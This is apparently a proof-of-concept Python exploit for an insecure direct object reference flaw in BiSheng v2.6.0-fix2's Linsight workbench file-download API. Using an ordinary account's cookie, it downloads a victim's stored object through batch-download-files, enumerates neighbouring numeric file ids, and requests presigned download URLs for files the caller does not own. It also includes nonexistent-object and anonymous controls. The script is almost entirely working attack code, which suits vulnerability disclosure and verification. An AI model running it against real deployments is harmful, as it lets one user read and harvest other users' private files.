#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 Linsight file download IDOR (CWE-639, CVSS 6.5)
# Dynamically verified 2026-11-22 against BiSheng v2.6.0-fix2.

import io
import json
import os
import re
import secrets
import sys
import urllib.error
import urllib.request
import zipfile

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
FRONTEND = os.environ.get("BISHENG_FRONTEND", "http://127.0.0.1:3001").rstrip("/")
TOKEN = os.environ.get("BISHENG_ACCESS_TOKEN", "")
BUCKET = os.environ.get("BISHENG_BUCKET", "bisheng")
VICTIM = os.environ.get("BISHENG_VICTIM_OBJECT", "original/69.txt")
SESSION_VERSION = os.environ.get("BISHENG_SESSION_VERSION_ID", "")
EXPECTED = os.environ.get("BISHENG_EXPECTED_CONTENT", "")
MARKER = "BISHENG_MARKER_" + secrets.token_hex(4)
COOKIE_NAME = "access_token_cookie"


def call(method, path, body=None, authenticated=True, base=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    request = urllib.request.Request((base or BASE) + path, data=data, method=method)
    request.add_header("Content-Type", "application/json")
    if authenticated and TOKEN:
        request.add_header("Cookie", COOKIE_NAME + "=" + TOKEN)
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.headers.get("Content-Type", ""), response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.headers.get("Content-Type", ""), exc.read()


def envelope(raw):
    try:
        return json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        return {}


def batch_download(object_name, member_name):
    body = {
        "zip_name": MARKER + "_" + member_name.replace(".", "_"),
        "file_info_list": [{"file_url": "/" + BUCKET + "/" + object_name, "file_name": member_name}],
    }
    status, content_type, raw = call("POST", "/api/v1/linsight/workbench/batch-download-files", body)
    data = b""
    names = []
    if status == 200 and "zip" in (content_type or ""):
        try:
            archive = zipfile.ZipFile(io.BytesIO(raw))
            names = archive.namelist()
            if names:
                data = archive.read(names[0])
        except Exception as exc:
            print("    zip parse failed: %r" % (exc,))
    return status, content_type, names, data, raw


def main():
    print("[*] target %s, victim object %s" % (BASE, VICTIM))
    if not TOKEN:
        print("[!] set BISHENG_ACCESS_TOKEN to the access_token_cookie value of a normal account")
        return 2

    # Case A: batch-download a victim object with the caller's own login.
    status, content_type, names, data, raw = batch_download(VICTIM, "a.txt")
    print("[*] A batch-download: HTTP %s content-type %s zip members %s" % (status, content_type, names))
    print("    content bytes %s snippet %r" % (len(data), data[:80]))
    if EXPECTED:
        print("    exact match against BISHENG_EXPECTED_CONTENT: %s"
              % (data.decode("utf-8", "replace") == EXPECTED))

    # Case B: derive and read the adjacent numeric file id (id + 1).
    match = re.match(r"^original/(\d+)(\.[A-Za-z0-9]+)$", VICTIM)
    if match:
        next_object = "original/%d%s" % (int(match.group(1)) + 1, match.group(2))
        status, content_type, names, data, raw = batch_download(next_object, "b.txt")
        print("[*] B enumerate %s: HTTP %s zip members %s content bytes %s"
              % (next_object, status, names, len(data)))
        print("    content snippet %r" % (data[:80],))

    # Case C: presign the victim object with a session version owned by the caller.
    if SESSION_VERSION:
        body = {"file_url": "/" + BUCKET + "/" + VICTIM,
                "session_version_id": SESSION_VERSION}
        status, content_type, raw = call("POST", "/api/v1/linsight/workbench/file_download", body)
        parsed = envelope(raw)
        file_path = (parsed.get("data") or {}).get("file_path") or ""
        print("[*] C file_download: HTTP %s status_code %s" % (status, parsed.get("status_code")))
        print("    presigned path %s" % file_path[:120])
        if file_path.startswith("/" + BUCKET + "/") and "X-Amz-Signature=" in file_path:
            dl_status, dl_type, dl_raw = call("GET", file_path, authenticated=False, base=FRONTEND)
            print("[*]    presigned GET: HTTP %s bytes %s snippet %r"
                  % (dl_status, len(dl_raw), dl_raw[:80]))
    else:
        print("[*] C skipped: set BISHENG_SESSION_VERSION_ID to a session version owned by your account")

    # Case D: negative control, a nonexistent object.
    status, content_type, names, data, raw = batch_download("original/999999999.txt", "none.txt")
    parsed = envelope(raw)
    print("[*] D nonexistent object: HTTP %s status_code %s body %s"
          % (status, parsed.get("status_code"), raw.decode("utf-8", "replace")[:160]))

    # Case E: anonymous control must be rejected.
    body = {"zip_name": MARKER + "_anon",
            "file_info_list": [{"file_url": "/" + BUCKET + "/" + VICTIM, "file_name": "x.txt"}]}
    status, content_type, raw = call("POST", "/api/v1/linsight/workbench/batch-download-files",
                                     body, authenticated=False)
    print("[*] E anonymous: HTTP %s body %s" % (status, raw.decode("utf-8", "replace")[:120]))
    return 0


if __name__ == "__main__":
    sys.exit(main())
